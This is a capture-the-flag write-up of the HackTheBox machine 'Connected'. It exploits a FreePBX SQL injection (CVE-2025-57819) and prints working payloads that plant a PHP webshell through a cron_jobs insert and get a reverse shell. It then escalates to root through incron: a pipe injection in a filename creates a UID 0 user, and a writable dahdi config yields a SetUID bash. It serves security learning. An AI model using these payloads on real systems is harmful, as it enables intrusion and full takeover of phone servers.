---
title: "HTB: Connected"
source: https://0xdf.gitlab.io/2026/12/12/htb-connected.html
source_host: 0xdf.gitlab.io
clip_date: 2026-12-13T02:45:42+08:00
trace_id: 1615a1c5-7585-484c-a313-cdd0062a70af
content_hash: 440fb1c77dd19b91f3f37ffc1a07980e481879455093ab20f3a7977d8421b57e
status: synced
tags:
  - 漏洞分析
  - Linux安全
series: null
feed_source: 0xdf·HTB/逆向
ai_summary: HTB Connected 是运行 FreePBX 16.0.40.7 的 Linux（CentOS 7）靶机，利用端点（endpoint）模块的未授权堆叠 SQL 注入向 cron_jobs 表写入任务，落地 webshell 取得 asterisk 用户，再借 incron 的 root 触发机制提权。
ai_summary_style: key-points
images_status:
  total: 14
  succeeded: 11
  failed_urls:
    - https://www.hackthebox.com/badge/image/377742
    - https://www.hackthebox.com/badge/image/377742
    - https://www.hackthebox.com/badge/image/541515
notion_page_id: 43475244-d011-81a9-ae55-c960a33e19e3
ioc:
  cves:
    - CVE-2025-57819
  cwes: []
  hashes:
    - 18c75f61b66c8309cd91d2bcace13895978e0356166b12e971e3b288a6b903ce
    - a8ed4f168fa04f0ff884079ad214e854004b9a5511d26c6c9f6080daaf590781
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> HTB Connected 是运行 FreePBX 16.0.40.7 的 Linux（CentOS 7）靶机，利用端点（endpoint）模块的未授权堆叠 SQL 注入向 cron_jobs 表写入任务，落地 webshell 取得 asterisk 用户，再借 incron 的 root 触发机制提权。
> 
> - **入口漏洞：** `/admin/ajax.php` 的 `brand` 参数存在未过滤注入，`'` 闭合字符串 + `;` 堆叠第二句 + `-- ` 注释余下部分，属 CVE-2025-57819（endpoint 模块需 <16.0.89，实机为 16.0.86.6）。
> - **获取 Shell：** 注入写入 `cron_jobs` 一条 `* * * * *` 任务，用 base64 解码生成 `<?php system($_GET['cmd']); ?>` 到 `/var/www/html/`，约 1–2 分钟内可用；404 表示未写入/未执行，500 表示转义出错。
> - **编码细节：** base64 中的 `+` 必须写成 `%2b`，否则被服务端解码为空格导致 webshell 损坏；访问时用 `%26` 转义 `&` 传多个参数。
> - **incron 机制：** `/etc/incron.d/{legacy,local,sysadmin}` 里的规则以 root 执行，asterisk 用户可写被监视目录；`sysadmin_manager` 按 `module.hook.params` 解析并校验模块签名文件后才 `system()` 执行 hook。
> - **三种提权：** ① 参数黑名单漏掉 `|`，创建文件名 `core.logrotate.x|useradd -o -u 0 -g 0 -M oxdf` 直接建 UID 0 用户；② 追加内容到可写的 `/etc/dahdi/init.conf`，触发 `dahdi_restart` 生成 SetUID bash；③ 覆写可写的 `ucp/hooks/logrotate` 并同步改写 `module.sig` 中的 SHA256 绕过签名校验，得到 root 反弹 shell。

[HTB: Connected](https://0xdf.gitlab.io/2026/12/12/htb-connected.html)

![](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/connected-cover.webp)

Connected is a Linux box running FreePBX. I’ll exploit an unauthenticated SQL injection that allows stacked queries to write a job into the FreePBX cron table, which drops a webshell and gets me a foothold. FreePBX uses incron to trigger root-level scripts when the web user writes to certain files, and I’ll abuse that three ways. First I’ll use a command injection in the name of the trigger file, then a writable config file that’s sourced by a restart script, and finally a writable hook script where I can also update the signature that’s meant to protect it.

## Box Info

[![Connected](https://0xdf.gitlab.io/icons/box-connected.webp)](https://hackthebox.com/machines/connected)

[Connected](https://hackthebox.com/machines/connected)

Easy

Retire Date 12 Dec 2026

![Linux](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/85d7b9cda22fbe98.png)

OS ![Linux](https://0xdf.gitlab.io/icons/Linux.webp)

Rated Difficulty ![Rated difficulty for Connected](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/connected-diff.webp)

![Rated difficulty for Connected](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/387690f5333840ee.png)

Radar Graph ![Radar chart for Connected](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/connected-radar.webp)

![Radar chart for Connected](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/743189a7037912a9.png)

User

00:04:00 [Ap4sh](https://app.hackthebox.com/users/377742)

![⚠️ 图片托管失败 · Ap4sh](https://www.hackthebox.com/badge/image/377742)

Root

00:08:42 [Ap4sh](https://app.hackthebox.com/users/377742)

Creator [PJ131](https://app.hackthebox.com/users/541515)

![⚠️ 图片托管失败 · PJ131](https://www.hackthebox.com/badge/image/541515)

## Recon

### Initial Scanning

`nmap` finds three open TCP ports, SSH (22), HTTP (80), and HTTPS (443):

```css
oxdf@hacky$ sudo nmap -p- --reason --min-rate 10000 10.129.245.100
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-02 16:20 UTC
Nmap scan report for 10.129.245.100
Host is up, received echo-reply ttl 63 (0.019s latency).
Not shown: 65532 filtered tcp ports (no-response)
PORT    STATE SERVICE REASON
22/tcp  open  ssh     syn-ack ttl 63
80/tcp  open  http    syn-ack ttl 63
443/tcp open  https   syn-ack ttl 63

Nmap done: 1 IP address (1 host up) scanned in 13.35 seconds
oxdf@hacky$ sudo nmap -p 22,80,443 -sCV 10.129.245.100
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-02 16:21 UTC
Nmap scan report for 10.129.245.100
Host is up (0.020s latency).

PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 4e:60:38:6f:e7:78:6c:ca:58:62:a1:f1:56:ae:8d:30 (RSA)
|   256 12:41:55:26:9d:ad:3d:e8:bf:4e:31:aa:d7:d1:a5:d2 (ECDSA)
|_  256 8e:b6:96:e0:21:83:5d:1d:ce:8d:e2:6a:dd:38:c6:75 (ED25519)
80/tcp  open  http     Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-title: Did not follow redirect to http://connected.htb/
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
443/tcp open  ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2025-11-30T14:07:27
|_Not valid after:  2026-11-30T14:07:27
|_ssl-date: TLS randomness does not represent time
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
| http-title: 404 Not Found
|_Requested resource was config.php
| http-robots.txt: 1 disallowed entry 
|_/

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 17.80 seconds
```

Based on the [OpenSSH and Apache](https://0xdf.gitlab.io/cheatsheets/os#red-hat--centos) versions, the host is likely running CentOS 7.

All of the ports show a TTL of 63, which matches the [expected TTL](https://0xdf.gitlab.io/cheatsheets/os#os-identification) for Linux one hop away.

There’s a redirect to `connected.htb` on port 80. I’ll use `ffuf` to bruteforce for subdomains that respond differently, but not find any. I’ll update my `hosts` file:

```
10.129.245.100 connected.htb
```

I’ll rescan port 80 with the hostname, but not find anything interesting.

The HTTPS TLS certificate shows a `commonName` of “pbxconnect”, which suggests a PBX system.

### Website - TCP 80 / 443

#### Site

Both pages load a [FreePBX](https://www.freepbx.org/) page:

![FreePBX landing page with links for FreePBX Administration, User Control Panel, Operator Panel, and Get Support, and a footer showing version 16.0.40.7](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/b6a093ef4cde9c3e.png)

![FreePBX landing page with links for FreePBX Administration, User Control Panel, Operator Panel, and Get Support, and a footer showing version 16.0.40.7](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-connected-b6a093ef4cde.webp)

A Private Branch Exchange (PBX) is a private telephone system that an organization runs for itself. It connects internal phones (extensions) to each other and routes calls between internal and external numbers.

I don’t see any differences between HTTP and HTTPS. Clicking on “FreePBX Administration” pops an auth prompt:

![FreePBX Administration login popup asking for a username and password](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c242406ce55515b8.png)

![FreePBX Administration login popup asking for a username and password](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-connected-c242406ce555.webp)

The “User Control Panel” link (and the UCP link at the top) leads to `/ucp/` which is a different login:

![User Control Panel login form with username and password fields, a forgot password link, and a remember me toggle](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/b1fe861b722ee5d9.png)

![User Control Panel login form with username and password fields, a forgot password link, and a remember me toggle](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-connected-b1fe861b722e.webp)

The “Operator Panel” link leads to `/admin/cxpanel/` which returns a failure:

![Operator Panel error page reading Offline system, resolving timed out after 5515 milliseconds](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/6cf3f36befb04194.png)

![Operator Panel error page reading Offline system, resolving timed out after 5515 milliseconds](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-connected-6cf3f36befb0.webp)

Not much I can do here legitimately without creds. Simple guesses like admin / admin fail.

#### Tech Stack

The HTTP response headers show Apache and PHP:

```yaml
HTTP/1.1 302 Found
Date: Wed, 02 Dec 2026 17:39:23 GMT
Server: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
X-Powered-By: PHP/7.4.16
Location: /admin
Content-Length: 0
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8
```

The page itself shows that this is FreePBX 16.0.40.7.

The 404 page matches the default [Apache 404](https://0xdf.gitlab.io/cheatsheets/404#apache--httpd):

![Default Apache 404 page saying the requested URL /0xdf was not found on this server](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-connected-02b84ea3b1b1.webp)

I’ll skip the directory brute force because it’s known open-source software.

## Shell as asterisk

### CVE-2025-57819 Background

Searching for “freepbx 16.0.40.7 cve” finds a lot of references to CVE-2025-57819:

![Search results for freepbx 16.0.40.7 cve, with most results referencing CVE-2025-57819, an unauthenticated SQL injection leading to remote code execution](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/a865de1930e7388d.png)

![Search results for freepbx 16.0.40.7 cve, with most results referencing CVE-2025-57819, an unauthenticated SQL injection leading to remote code execution](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-connected-a865de1930e7.webp)

NIST describes [CVE-2025-57819](https://nvd.nist.gov/vuln/detail/cve-2025-57819) as:

> FreePBX is an open-source web-based graphical user interface. FreePBX 15, 16, and 17 endpoints are vulnerable due to insufficiently sanitized user-supplied data allowing unauthenticated access to FreePBX Administrator leading to arbitrary database manipulation and remote code execution. This issue has been patched in endpoint versions 15.0.66, 16.0.89, and 17.0.3.

The patched versions are for the endpoint module, not for FreePBX itself, so the 16.0.40.7 on the page doesn’t tell me if this instance is vulnerable. I’ll have to try it.

This vulnerability was added to the [CISA KEV list](https://www.cisa.gov/known-exploited-vulnerabilities-catalog?field_cve=CVE-2025-57819) in August 2025.

The issue is an unauthenticated stacked-queries SQL injection in the `/admin/ajax.php` endpoint on FreePBX. Because of how FreePBX works, this allows writing into the `cron_jobs` table and getting RCE.

### Manual Exploitation

There isn’t a great detailed writeup of this vulnerability, but [this POC](https://github.com/watchtowrlabs/watchTowr-vs-FreePBX-CVE-2025-57819) is cited in the original NIST release. The key HTTP request is on [lines 40-44](https://github.com/watchtowrlabs/watchTowr-vs-FreePBX-CVE-2025-57819/blob/main/watchTowr-vs-FreePBX-CVE-2025-57819.py#L40-L44):

```python
target_url = '%sadmin/ajax.php' % host
payload_rce = '?module=FreePBX\\modules\\endpoint\\ajax&command=model&template=x&model=model&brand=x\' ;INSERT INTO cron_jobs (modulename,jobname,command,class,schedule,max_runtime,enabled,execution_order) VALUES (\'sysadmin\',\'watchTowr-%s\',\'echo "PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8%%2bCg=="|base64 -d >/var/www/html/this-is-an-ioc-not-actually-watchTowr-%s.php\',NULL,\'* * * * *\',30,1,1) -- ' % (suffix, suffix)

print('[+] Sending exploit request')
requests.get(target_url + payload_rce, verify = False)
```

The injection is in the `brand` parameter. The `'` closes the string in the original query, the `;` starts a second query, and the trailing `--` comments out whatever is left of the original.

This payload is injecting to write to the `cron_jobs` table a job that will run (where `%s` is a random number):

```bash
echo "PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+Cg=="|base64 -d >/var/www/html/this-is-an-ioc-not-actually-watchTowr-%s.php
```

That writes a simple PHP webshell:

```php
<?php system($_GET['cmd']); ?>
```

The schedule of `* * * * *` means the job runs every minute.

Visiting `/admin/ajax.php` shows a simple JSON failure message:

![Firefox JSON viewer at /admin/ajax.php showing the error ajaxRequest declined](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/97d8801c389f51a9.png)

![Firefox JSON viewer at /admin/ajax.php showing the error ajaxRequest declined](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-connected-97d8801c389f.webp)

I’m going to make a new payload that replaces their filename with `0xdf.php`, the job name with “0xdf”, and removing all the Python escaping. The resulting full URL is:

```bash
https://connected.htb/admin/ajax.php?module=FreePBX\modules\endpoint\ajax&command=model&template=x&model=model&brand=x' ;INSERT INTO cron_jobs (modulename,jobname,command,class,schedule,max_runtime,enabled,execution_order) VALUES ('sysadmin','0xdf','echo "PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8%2bCg=="|base64 -d >/var/www/html/0xdf.php',NULL,'* * * * *',30,1,1) -- -
```

The `%2b` is a URL-encoded `+` in the base64 string. Left as a `+`, the server would decode it as a space and break the webshell.

Putting this into Firefox returns an exception:

![Firefox JSON viewer showing a Whoops ErrorException from the endpoint module's model.php at line 144, trying to access array offset on value of type bool](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/75bd1416cf8d1b6a.png)

![Firefox JSON viewer showing a Whoops ErrorException from the endpoint module's model.php at line 144, trying to access array offset on value of type bool](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-connected-75bd1416cf8d.webp)

This crash is what success looks like. Within two minutes I have a webshell at `/0xdf.php`:

```
oxdf@hacky$ curl http://connected.htb/0xdf.php?cmd=id
uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
```

If the webshell returns a 404 error, it didn’t write, or the job hasn’t run yet:

```html
oxdf@hacky$ curl http://connected.htb/0xdf.php?cmd=id
<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /0xdf.php was not found on this server.</p>
</body></html>
```

If the webshell returns a 500, it didn’t write correctly (and is crashing PHP):

```typescript
oxdf@hacky$ curl http://connected.htb/0xdf.php?cmd=id
oxdf@hacky$ curl -I http://connected.htb/0xdf.php?cmd=id
HTTP/1.0 500 Internal Server Error
Date: Wed, 02 Dec 2026 22:58:16 GMT
Server: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
X-Powered-By: PHP/7.4.16
Connection: close
Content-Type: text/html; charset=UTF-8
```

This is likely due to an escaping issue moving from the payload in the Python script to what I paste into Firefox.

### Script Exploit

I can also just use the watchTowr Labs exploit:

```css
oxdf@hacky$ git clone https://github.com/watchtowrlabs/watchTowr-vs-FreePBX-CVE-2025-57819.git
Cloning into 'watchTowr-vs-FreePBX-CVE-2025-57819'...
remote: Enumerating objects: 10, done.
remote: Counting objects: 100% (10/10), done.
remote: Compressing objects: 100% (10/10), done.
remote: Total 10 (delta 2), reused 0 (delta 0), pack-reused 0 (from 0)
Receiving objects: 100% (10/10), 5.65 KiB | 1.41 MiB/s, done.
Resolving deltas: 100% (2/2), done.
oxdf@hacky$ cd watchTowr-vs-FreePBX-CVE-2025-57819/
```

I like to [run with `uv`](https://0xdf.gitlab.io/cheatsheets/uv#scripts), so I’ll need to use the `--with` flag to call out libraries to include (and it’ll handle installing them into a virtual environment for me):

```typescript
oxdf@hacky$ uv run --with urllib3,requests watchTowr-vs-FreePBX-CVE-2025-57819.py -H http://connected.htb
                         __         ___  ___________                   
         __  _  ______ _/  |__ ____ |  |_\__    ____\____  _  ________ 
         \ \/ \/ \__  \    ___/ ___\|  |  \|    | /  _ \ \/ \/ \_  __ \
          \     / / __ \|  | \  \___|   Y  |    |(  <_> \     / |  | \/
           \/\_/ (____  |__|  \___  |___|__|__  | \__  / \/\_/  |__|   
                                  \/          \/     \/                            
          
        watchTowr-vs-FreePBX-CVE-2025-57819.py
        (*) CVE-2025-57819 Detection Artifact Generator: FreePBX Auth Bypass + SQL Injection to RCE

          - Piotr and Sonny of watchTowr

[+] FreePBX CVE-2025-57819 Detection Artifact Generator started
[+] Sending exploit request
[+] Waiting 2 minutes for DAG script to be created
[+] VULNERABLE - webshell found: http://connected.htb/this-is-an-ioc-not-actually-watchTowr-dganjyb7wk.php?cmd=hostname
[+] Cleaning.sh malicious cron_job - please confirm manually that there is no malicious entries in asterisk.cron_jobs table
```

It runs the SQL injection, and then looks for the webshell. I can verify it’s there:

```
oxdf@hacky$ curl http://connected.htb/this-is-an-ioc-not-actually-watchTowr-dganjyb7wk.php?cmd=id
uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
```

### Shell

To get a shell, I can just enter a [bash reverse shell](https://www.youtube.com/watch?v=OjkVep2EIlw) into either webshell in Firefox:

![Firefox URL bar with a URL-encoded bash reverse shell to 10.10.15.169 on port 443 in the webshell's cmd parameter](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/42f9ad1a5d8f466b.png)

![Firefox URL bar with a URL-encoded bash reverse shell to 10.10.15.169 on port 443 in the webshell's cmd parameter](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-connected-42f9ad1a5d8f.webp)

The `&` characters are URL-encoded as `%26` so that they aren’t treated as the start of a new parameter.

On sending, it’ll connect:

```haskell
oxdf@hacky$ nc -lnvp 443
Listening on 0.0.0.0 443
Connection received on 10.129.245.100 54824
bash: no job control in this shell
______                   ______ ______ __   __
|  ___|                  | ___ \| ___ \\ \ / /
| |_    _ __   ___   ___ | |_/ /| |_/ / \ V / 
|  _|  | '__| / _ \ / _ \|  __/ | ___ \ /   \ 
| |    | |   |  __/|  __/| |    | |_/ // /^\ \
\_|    |_|    \___| \___|\_|    \____/ \/   \/
                                              
                                              
NOTICE! You have 3 notifications! Please log into the UI to see them!
Current Network Configuration
+-----------+-------------------+---------------------------+
| Interface | MAC Address       | IP Addresses              |
+-----------+-------------------+---------------------------+
| eth0      | A2:DE:AD:DC:43:3A | 10.129.245.100            |
|           |                   | fe80::82bd:1bcb:a990:dd3b |
+-----------+-------------------+---------------------------+

Please note most tasks should be handled through the GUI.
You can access the GUI by typing one of the above IPs in to your web browser.
For support please visit: 
    http://www.freepbx.org/support-and-professional-services

+---------------------------------------------------------------------+
| This machine is not activated.  Activating your system ensures that |
| your machine is eligible for support and that it has the ability to |
| install Commercial Modules.                                         |
|                                                                     |
| If you already have a Deployment ID for this machine, simply run:   |
|                                                                     |
|    fwconsole sysadmin activate deploymentid                         |
|                                                                     |
| to assign that Deployment ID to this system. If this system is new, |
| please go to Activation (which is on the System Admin page in the   |
| Web UI) and create a new Deployment there.                          |
+---------------------------------------------------------------------+

[asterisk@connected html]$
```

There’s a hang every time it loads the NIC information. Once the shell comes back, I’ll upgrade my shell (waiting again when it hangs):

```powershell
[asterisk@connected html]$ script /dev/null -c bash
...[snip]...
[asterisk@connected html]$ ^Z
[1]+  Stopped                 nc -lnvp 443
oxdf@hacky$ stty raw -echo; fg
nc -lnvp 443
            ‍reset
unknown terminal type unknown
Terminal type? xterm

Erase set to delete.
Kill set to control-U (^U).
Interrupt set to control-C (^C).
[asterisk@connected html]$ 
```

And I can grab `user.txt` from the `/home/asterisk` directory:

```
[asterisk@connected asterisk]$ cat user.txt
2a6f55c0************************
```

With a shell, I can also confirm why the exploit worked. The endpoint module is version 16.0.86.6, which is below the patched 16.0.89:

```
[asterisk@connected asterisk]$ fwconsole ma list | grep endpoint
| endpoint            | 16.0.86.6  | Enabled                           | Commercial  | Sangoma   |
```

## Shell as root

### Enumeration

#### Users

The asterisk user’s home directory is a little more full than some completely empty ones on HTB machines:

```
[asterisk@connected asterisk]$ ls -la
total 28
drwxr-xr-x. 10 asterisk asterisk 274 Jun  4 11:23 .
drwxr-xr-x.  3 root     root      22 May 21  2026 ..
-rw-------   1 asterisk asterisk  13 Jun  4 11:24 .asterisk_history
-rw-------   1 asterisk asterisk  59 Dec  2 23:03 .bash_history
-rw-r--r--.  1 asterisk asterisk  18 Dec  6  2016 .bash_logout
-rw-r--r--.  1 asterisk asterisk 193 Dec  6  2016 .bash_profile
-rw-r--r--.  1 asterisk asterisk 231 Dec  6  2016 .bashrc
drwxrwxr-x   3 asterisk asterisk  18 Jun  4 11:23 .cache
drwxr-xr-x.  4 asterisk asterisk  37 Jun  4 11:23 .config
drwxrwxr-x.  2 asterisk asterisk  83 Nov 30  2025 .gnupg
drwxr-xr-x.  4 asterisk asterisk  28 Nov 30  2025 .node
drwxr-xr-x.  3 asterisk asterisk  20 Nov 30  2025 .node-gyp
drwxr-xr-x.  5 asterisk asterisk  86 Nov 30  2025 .npm
-rw-r--r--.  1 asterisk asterisk  18 Nov 30  2025 .npmrc
-rw-r--r--   1 asterisk asterisk   0 May 19  2026 .odbc.ini
drwxr-xr-x.  3 asterisk asterisk  17 Nov 30  2025 .package_cache
drwxrwxr-x.  5 asterisk asterisk 165 Nov 30  2025 .pm2
-rw-r-----   1 root     asterisk  33 Dec  2 16:18 user.txt
```

The `.pm2` directory is from pm2, a NodeJS process manager. The `.bash_history` shows that someone tried to escalate to root by password with `su`:

```
[asterisk@connected asterisk]$ cat .bash_history 
su root
resdet
reset
id
exit
script /dev/null -c bash
exit
```

There are no other home directories in `/home`, and that matches the users with shells set in `passwd`:

```bash
[asterisk@connected /]$ cat /etc/passwd | grep 'sh$'
root:x:0:0:root:/root:/bin/bash
asterisk:x:999:1000::/home/asterisk:/bin/bash
```

#### incron

The filesystem root looks very typical:

```
[asterisk@connected /]$ ls
bin   dev  home  lib64  mnt  proc  run   srv  tftpboot  usr
boot  etc  lib   media  opt  root  sbin  sys  tmp       var
```

`tftpboot` is interesting, but standard on FreePBX.

In `/etc`, there is evidence of an [incron](https://github.com/ar-/incron) install, including an `incron.d` directory with three files:

```
[asterisk@connected incron.d]$ ls
legacy  local  sysadmin
```

incron is like cron, but instead of running commands on a schedule, it runs them when something happens to a file or directory. The tables in `/etc/incron.d` are system tables, and their commands run as root.

The files here are of the following format:

```
<path> <mask> <command>
```

The `legacy` file has:

```bash
/var/spool/asterisk/sysadmin/vpnget IN_CLOSE_WRITE /usr/sbin/sysadmin_openvpn -d
/var/spool/asterisk/sysadmin/intrusion_detection_stop IN_CLOSE_WRITE /etc/init.d/fail2ban stop
/var/spool/asterisk/sysadmin/update_system_cron IN_CLOSE_WRITE /usr/sbin/sysadmin_update_set_cron
/var/spool/asterisk/sysadmin/portmgmt_setup IN_CLOSE_WRITE /usr/sbin/sysadmin_portmgmt
/var/spool/asterisk/sysadmin/wanrouter_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_wanrouter_restart
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
/usr/local/asterisk/ha_trigger IN_CLOSE_WRITE /usr/sbin/sysadmin_ha
```

The top line says that whenever the `vpnget` file is closed with a write it will run `sysadmin_openvpn -d`.

The `local` file has:

```bash
/usr/local/asterisk/incron IN_CLOSE_WRITE /usr/bin/sysadmin_manager --local $#
```

`$#` is the name of the file that triggered the event.

`sysadmin` is:

```bash
/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```

Two of these rules run `sysadmin_manager`, which is a PHP script:

```
[asterisk@connected hooks]$ file /usr/bin/sysadmin_manager 
/usr/bin/sysadmin_manager: PHP script, ASCII text executable
```

It takes the name of the file as `$request`, and expects it to look like `modulename.hookname.params`:

```php
// Validate it matches the format of modulename_hookname, or modulename.hookname.params
if (!preg_match('/^(\w+)_([\w-]+)$/', $request, $parts)) {
        // No?  How about modulename.hookname.params?
        if (!preg_match('/^([\w_]+)\.([\w-]+)(?:\.(.+))?$/', $request, $parts)) {
                syslog(LOG_ERR, "Invalid hook format");
                exit;
        }
}

$module = $parts[1];
$hook = $parts[2];
```

It uses the module and hook names to find a hook script and a signature file:

```bash
        $sigfile = "/var/www/html/admin/modules/$module/module.sig";
        $hookfile = "/var/www/html/admin/modules/$module/hooks/$hook";
```

It checks that the signature file is signed by a key on an allow list, and that the hash of the hook script matches the entry in the signature file. If that all passes, it checks the params for dangerous characters and runs the hook:

```php
// Extra double sanity check.
if (preg_match('/[`\'"$><&;]/', $params)) {
        syslog(LOG_ERR, "Detected invalid char in params. You must use base64 to pass unusual chars to a hook.");
        exit;
}
...[snip]...
syslog(LOG_DEBUG, "Security check passed. Running '$hookfile $params'");
system("$hookfile $params");
```

The asterisk user owns and can write to the directories these rules watch:

```swift
[asterisk@connected hooks]$ ls -ld /var/spool/asterisk/incron /var/spool/asterisk/sysadmin /usr/local/asterisk/incron
drwxrwxrwx. 2 asterisk asterisk    6 Apr 15  2021 /usr/local/asterisk/incron
drwxrwxr-x. 2 asterisk asterisk    6 Dec  6 02:10 /var/spool/asterisk/incron
drwxrwxr-x. 2 asterisk asterisk 4096 Nov 30  2025 /var/spool/asterisk/sysadmin
```

### incron Privesc Background

There’s a funny [post from 2021](https://community.freepbx.org/t/incron-files-how-are-they-used-what-uses-them/79247) in the FreePBX forums where a user asks:

> I see a lot of incron related files on the system but not a lot of content. What are these used for in the freepbx system?

And the top response is:

> They are used for “privilege escalation’ whereby an arbitrary event that writes to a user owned file can trigger an action that would not be safe for the said user to do directly. Kindof a 2FA thing where the second factor is the implicitly trusted system itself noticing and acting appropriately on that filesystem ‘event’

It’s not clear to me if this is a joke or they seriously think this is a good idea! But it’s something I can abuse.

There are actually several ways to abuse this. I’ll show three (though there are likely more):

-   Command Injection
-   Writable Executed File
-   Writable UCP Hook

### via logrotate Command Injection

Both triggers in `sysadmin` and `local` run `/usr/bin/sysadmin_manager $#` (`local` with the `--local` flag):

```bash
/usr/local/asterisk/incron IN_CLOSE_WRITE /usr/bin/sysadmin_manager --local $#
/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```

The list of blocked characters in the params is missing `|`. If I create a file named `core.logrotate.<params>`, it will find the `logrotate` hook in the `core` module, which passes the signature checks, and run it with my params passed to `system`. I’ll use a `|` in the params to add a second command:

```
[asterisk@connected etc]$ printf '' > '/var/spool/asterisk/incron/core.logrotate.x|useradd -o -u 0 -g 0 -M oxdf' 
```

incron will run `sysadmin_manager` as root with that filename as a single argument:

```bash
/usr/bin/sysadmin_manager core.logrotate.x|useradd -o -u 0 -g 0 -M oxdf
```

`sysadmin_manager` splits that into the `core` module, the `logrotate` hook, and the params, and passes this to `system`:

```bash
/var/www/html/admin/modules/core/hooks/logrotate x|useradd -o -u 0 -g 0 -M oxdf
```

`-u 0 -g 0` sets the user and group IDs to 0, and `-o` allows a user ID that’s already in use. `-M` skips creating a home directory. That creates a user named oxdf who is effectively root:

```ruby
[asterisk@connected dahdi]$ grep oxdf /etc/passwd
oxdf:x:0:0::/home/oxdf:/bin/bash
```

I can try to `su`, but I don’t know the password. I’ll set it, and switch to the user:

```ruby
[asterisk@connected etc]$ printf '' > '/var/spool/asterisk/incron/core.logrotate.x|echo oxdf:0xdf0xdf|chpasswd' 
[asterisk@connected etc]$ su oxdf
Password: 
bash-4.2# id
uid=0(root) gid=0(root) groups=0(root)
```

And grab the flag:

```
bash-4.2# cat /root/root.txt
d3cb2bb0************************
```

### via Writable Dahdi Config

One line in the incron leads to a path that includes a writable file:

```bash
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
```

DAHDI is the Digium Asterisk Hardware Device Interface, the drivers Asterisk uses to talk to telephony hardware cards.

The file that runs is a shell script:

```swift
[asterisk@connected dahdi]$ file /usr/sbin/sysadmin_dahdi_restart 
/usr/sbin/sysadmin_dahdi_restart: POSIX shell script, ASCII text executable
[asterisk@connected dahdi]$ ls -l /usr/sbin/sysadmin_dahdi_restart
-rwxr-xr-x. 1 root root 157 Apr 15  2021 /usr/sbin/sysadmin_dahdi_restart
```

I can’t modify this. It is very short:

```bash
#!/bin/sh

/etc/init.d/asterisk stop                                          

sleep 5

/etc/init.d/dahdi restart

sleep 5

export PATH=$PATH:/usr/local/sbin/:/usr/local/bin/                 
`which amportal` start   
```

This stops the `asterisk` service and restarts the `dahdi` service. Then it runs `amportal start`.

In `/etc/init.d/dahdi` there’s this line:

```bash
[ -r /etc/dahdi/init.conf ] && . /etc/dahdi/init.conf
```

If `/etc/dahdi/init.conf` exists, source it (which is equivalent to running it). And that file is owned and writable by asterisk:

```
[asterisk@connected asterisk]$ ls -l /etc/dahdi/init.conf 
-rw-r--r-- 1 asterisk asterisk 824 Dec  4 19:30 /etc/dahdi/init.conf
```

I’ll add some lines at the bottom to create a SetUID copy of `bash`:

```swift
[asterisk@connected asterisk]$ echo -e '\ncp /bin/bash /home/asterisk/0xdf\nchmod 6777 /home/asterisk/0xdf\n' | tee -a /etc/dahdi/init.conf  

